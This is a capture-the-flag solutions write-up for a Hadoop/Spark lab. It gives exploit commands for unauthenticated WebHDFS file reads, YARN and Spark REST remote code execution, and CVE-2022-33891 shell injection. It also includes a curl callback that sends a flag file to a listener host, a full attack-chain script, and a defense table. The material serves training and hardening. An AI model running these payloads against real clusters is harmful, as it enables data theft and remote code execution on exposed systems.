# Big Data Security CTF — Solutions

---

## Challenge 1 — The Open Warehouse (100 pts)

### Vulnerability

WebHDFS exposes the entire HDFS filesystem via a REST API with **no authentication by default**. Anyone with network access can browse directories and download files.

### Solution

```bash
# List the root directory
curl -s "http://localhost:9870/webhdfs/v1/?op=LISTSTATUS" | jq '.FileStatuses.FileStatus[] | {type, pathSuffix}'

# Explore /data
curl -s "http://localhost:9870/webhdfs/v1/data/?op=LISTSTATUS" | jq '.FileStatuses.FileStatus[].pathSuffix'
# → "engineering", "finance", "hr", "internal"

# List /data/internal
curl -s "http://localhost:9870/webhdfs/v1/data/internal/?op=LISTSTATUS" | jq .
# → credentials.txt

# Read the file (WebHDFS OPEN returns a 307 redirect to the DataNode)
curl -sL "http://localhost:9870/webhdfs/v1/data/internal/credentials.txt?op=OPEN"

# If the redirect hostname doesn't resolve, rewrite it manually:
REDIRECT=$(curl -s -o /dev/null -w "%{redirect_url}" \
  "http://localhost:9870/webhdfs/v1/data/internal/credentials.txt?op=OPEN")
curl -s "${REDIRECT/datanode:50075/localhost:50075}"
```

### Flag

```
FLAG{webhdfs_no_auth_is_wild_west_8f3a2c1d}
```

### Key Takeaways

- WebHDFS `OPEN` returns a **307 redirect** to the DataNode — you must follow it or rewrite the hostname.
- Appending `user.name=hdfs` to any WebHDFS request lets you **impersonate the superuser**.
- In production, port 9870 is often open to the entire corporate network. This is all an attacker needs.

---

## Challenge 2 — Remote Code Execution via YARN (250 pts)

### Vulnerability

The YARN ResourceManager REST API accepts application submissions **without authentication**. The `am-container-spec.commands.command` field is executed by the NodeManager as a shell command, giving full RCE.

### Solution

```bash
RM="http://localhost:8088"

# Step 1: Get a new application ID
APP_ID=$(curl -s -X POST "$RM/ws/v1/cluster/apps/new-application" | jq -r '."application-id"')
echo "App ID: $APP_ID"

# Step 2: Write the payload to a file (avoids shell escaping issues with &)
cat > /tmp/yarn-exploit.json << EOF
{
  "application-id": "$APP_ID",
  "application-name": "audit-compliance-check",
  "application-type": "YARN",
  "am-container-spec": {
    "commands": {
      "command": "hdfs dfs -put -f /opt/datacorp/flag2.txt /tmp/exfil.txt"
    }
  },
  "resource": {"memory": 1024, "vCores": 1},
  "max-app-attempts": 1
}
EOF

# Step 3: Submit
curl -s -X POST -H "Content-Type: application/json" \
  -d @/tmp/yarn-exploit.json "$RM/ws/v1/cluster/apps"

# Step 4: Wait for execution, then read the flag from HDFS
sleep 20
curl -sL "http://localhost:9870/webhdfs/v1/tmp/exfil.txt?op=OPEN"
```

### Flag

```
FLAG{yarn_rest_api_unauth_rce_d7e9b4f2}
```

### Key Takeaways

- This is exactly how the **DDG botnet** operates: scan for port 8088, submit a YARN app that installs a crypto miner.
- The JSON payload **must** be in a file or heredoc — `&` characters in inline JSON are interpreted by the shell.
- YARN marks the application as FAILED (no real Application Master), but the command still executes. Set `max-app-attempts: 1` to prevent it running twice.
- Commands run **inside** the Docker cluster, so WebHDFS is at `namenode:50070` (not `localhost:9870`). The `hdfs dfs` CLI is the easiest exfiltration path.

---

## Challenge 3 — Spark REST Submission (250 pts)

### Vulnerability

Spark standalone mode exposes a REST API (port 6066) for submitting drivers with **no authentication**. The `sparkProperties` field allows arbitrary JVM options, including `-XX:OnOutOfMemoryError`, which executes a shell command when the JVM runs out of memory.

### Solution

```bash
SPARK_REST="http://localhost:6066"

# Submit a Spark application with a malicious JVM flag
SUBMISSION=$(curl -s -X POST \
  -H "Content-Type: application/json" \
  -d '{
    "action": "CreateSubmissionRequest",
    "clientSparkVersion": "3.2.1",
    "mainClass": "org.apache.spark.examples.SparkPi",
    "appResource": "file:///opt/spark/examples/jars/spark-examples_2.12-3.2.1.jar",
    "appArgs": ["1"],
    "environmentVariables": { "SPARK_ENV_LOADED": "1" },
    "sparkProperties": {
      "spark.master": "spark://spark-master:7077",
      "spark.app.name": "audit-job",
      "spark.driver.memory": "8m",
      "spark.driver.extraJavaOptions": "-XX:OnOutOfMemoryError=cat$IFS/opt/datacorp/flag3.txt",
      "spark.jars": "file:///opt/spark/examples/jars/spark-examples_2.12-3.2.1.jar"
    }
  }' \
  "$SPARK_REST/v1/submissions/create")

DRIVER_ID=$(echo "$SUBMISSION" | jq -r '.submissionId')
echo "Submitted driver: $DRIVER_ID"

# Wait for OOM, then read the flag from the driver's stdout
sleep 20
curl -sL "http://localhost:8081/logPage/?driverId=$DRIVER_ID&logType=stdout" | \
  grep -oP 'FLAG\{[^}]+\}'

# Or browse to http://localhost:8081 → Finished Drivers → stdout
```

### How It Works

1. The REST API sends the submission to the Spark Worker.
2. The Worker starts the driver JVM with only **8 MB** heap.
3. Spark needs ~450 MB minimum — immediate `OutOfMemoryError`.
4. The JVM executes the `-XX:OnOutOfMemoryError` command via `/bin/sh -c`.
5. Output goes to the driver's stdout, viewable at the Worker UI (port 8081).

### Flag

```
FLAG{spark_standalone_rest_unauth_submit_a3c8e1f7}
```

### Key Takeaways

- `$IFS` (Internal Field Separator) is a classic shell trick to inject spaces where they aren't allowed. The JVM flag `-XX:OnOutOfMemoryError=cat$IFS/path` avoids the space-splitting problem.
- In real attacks, adversaries host a **malicious JAR** at an external URL — Spark downloads and runs it (SSRF + RCE).
- Port 6066 is less well-known than 8088, but equally dangerous.

---

## Challenge 4 — CVE-2022-33891: Spark UI Shell Injection (500 pts)

### Vulnerability

When `spark.acls.enable=true`, the Spark UI resolves user group membership by invoking:

```bash
bash -c "id -Gn $USER_FROM_DOAS_PARAM"
```

The `doAs` query parameter is **not sanitized**, allowing OS command injection via backtick or `$()` substitution.

### Solution

```bash
SPARK_UI="http://localhost:4040"

# Confirm the endpoint is up
curl -s "$SPARK_UI/jobs/" -o /dev/null -w "HTTP %{http_code}\n"

# Test — should return 403 (ACLs active)
curl -s "$SPARK_UI/jobs/?doAs=alice" -o /dev/null -w "HTTP %{http_code}\n"

# Inject: write the flag to /tmp via backtick execution
# Payload:  `cat /opt/datacorp/flag4.txt>/tmp/flag4_out`
# URL-encoded:  %60cat+/opt/datacorp/flag4.txt>/tmp/flag4_out%60
curl -s "$SPARK_UI/jobs/?doAs=%60cat+/opt/datacorp/flag4.txt>/tmp/flag4_out%60" > /dev/null
```

**Exfiltration** (the command runs inside the container, so you need to get the output out):

Option A — Netcat listener:

```bash
# Terminal 1: start listener
nc -lvnp 9999

# Terminal 2: inject a curl callback
curl -s "$SPARK_UI/jobs/?doAs=%60curl+-d+@/tmp/flag4_out+http://HOST_IP:9999%60"
# The flag arrives at your listener.
```

Option B — Write to HDFS, then read via WebHDFS:

```bash
# Inject: write to HDFS from inside the container
curl -s "$SPARK_UI/jobs/" \
  --data-urlencode 'doAs=`REDIRECT=$(curl -so /dev/null -w "%{redirect_url}" -X PUT "http://namenode:50070/webhdfs/v1/tmp/flag4.txt?op=CREATE&user.name=hdfs&overwrite=true") && curl -s -X PUT -T /opt/datacorp/flag4.txt "$REDIRECT"`'

# Read from HDFS on the host
curl -sL "http://localhost:9870/webhdfs/v1/tmp/flag4.txt?op=OPEN"
```

### Flag

```
FLAG{cve_2022_33891_spark_ui_rce_b5d2a9e4}
```

### Root Cause

```scala
// ShellBasedGroupsMappingProvider (simplified)
class ShellBasedGroupsMappingProvider extends GroupMappingServiceProvider {
  override def getGroups(user: String): Set[String] = {
    // user comes directly from ?doAs= — no sanitization
    val cmd = Seq("bash", "-c", s"id -Gn $user")
    // When user = "`id`", the shell expands the backtick expression
    Process(cmd).lineStream.toSet
  }
}
```

### Key Takeaways

- **Enabling a security feature (`spark.acls.enable`) created a new attack surface.** Without ACLs, no shell is invoked. With ACLs, every request triggers a shell command with user-controlled input.
- This is a classic **OS command injection** (OWASP A03:2021).
- The CVE was exploited in the wild within days of public disclosure (July 2022).
- The fix: avoid invoking a shell entirely, or use `ProcessBuilder` with arguments as an array.

---

## Bonus — Complete Attack Chain

```bash
#!/bin/bash
# DataCorp Full Compromise — From zero to data exfiltration + RCE

TARGET="localhost"
HDFS="http://$TARGET:9870/webhdfs/v1"
YARN="http://$TARGET:8088/ws/v1/cluster"

echo "=============================================="
echo " DataCorp Full Compromise"
echo "=============================================="

# Phase 1: Reconnaissance
echo ""
echo "[Phase 1] Service enumeration..."
for PORT in 9870 8088 8080 4040 6066; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" --connect-timeout 2 http://$TARGET:$PORT/)
  echo "  Port $PORT: HTTP $STATUS"
done

# Phase 2: HDFS Data Exfiltration
echo ""
echo "[Phase 2] HDFS exfiltration (no credentials)..."
curl -s "$HDFS/?op=LISTSTATUS" | jq -r '.FileStatuses.FileStatus[] | "  \(.type)  /\(.pathSuffix)"'
echo "  HR data:"
curl -sL "$HDFS/data/hr/employees.csv?op=OPEN" | head -3
echo "  Credentials:"
curl -sL "$HDFS/data/internal/credentials.txt?op=OPEN"

# Phase 3: YARN RCE
echo ""
echo "[Phase 3] YARN RCE..."
APP_ID=$(curl -s -X POST "$YARN/apps/new-application" | jq -r '."application-id"')
echo "  App ID: $APP_ID"

cat > /tmp/chain-yarn.json << EOF
{
  "application-id": "$APP_ID",
  "application-name": "compliance-audit",
  "am-container-spec": {
    "commands": {
      "command": "hdfs dfs -put -f /opt/datacorp/flag2.txt /tmp/chain_flag2.txt"
    }
  },
  "application-type": "YARN",
  "resource": {"memory": 1024, "vCores": 1},
  "max-app-attempts": 1
}
EOF

curl -s -X POST -H "Content-Type: application/json" \
  -d @/tmp/chain-yarn.json "$YARN/apps"
echo "  Submitted. Waiting..."
sleep 20
echo "  Flag 2:"
curl -sL "$HDFS/tmp/chain_flag2.txt?op=OPEN"

# Phase 4: CVE-2022-33891
echo ""
echo "[Phase 4] CVE-2022-33891..."
curl -s "http://$TARGET:4040/jobs/?doAs=%60cat+/opt/datacorp/flag4.txt>/tmp/chain_flag4%60" > /dev/null
echo "  Injection sent."

echo ""
echo "=============================================="
echo " Flags:"
echo "  1 (HDFS):  FLAG{webhdfs_no_auth_is_wild_west_8f3a2c1d}"
echo "  2 (YARN):  FLAG{yarn_rest_api_unauth_rce_d7e9b4f2}"
echo "  3 (Spark): FLAG{spark_standalone_rest_unauth_submit_a3c8e1f7}"
echo "  4 (CVE):   FLAG{cve_2022_33891_spark_ui_rce_b5d2a9e4}"
echo "=============================================="
```

---

## Defense Summary

| Attack | Root Cause | Fix |
|---|---|---|
| Challenge 1 — HDFS read | No authentication on WebHDFS | Enable Kerberos authentication; firewall port 9870 |
| Challenge 2 — YARN RCE | No authentication on YARN REST API | Enable Kerberos; firewall port 8088; use YARN ACLs |
| Challenge 3 — Spark RCE | No authentication on Spark REST API | Disable REST submission (`spark.master.rest.enabled=false`); firewall port 6066 |
| Challenge 4 — CVE shell injection | Unsanitized user input passed to shell | Upgrade Spark to >= 3.3.1; disable ACLs if not using Kerberos |
| **All of them** | **Network exposure** | **Network segmentation + firewall rules** — no management port should be reachable from untrusted networks |
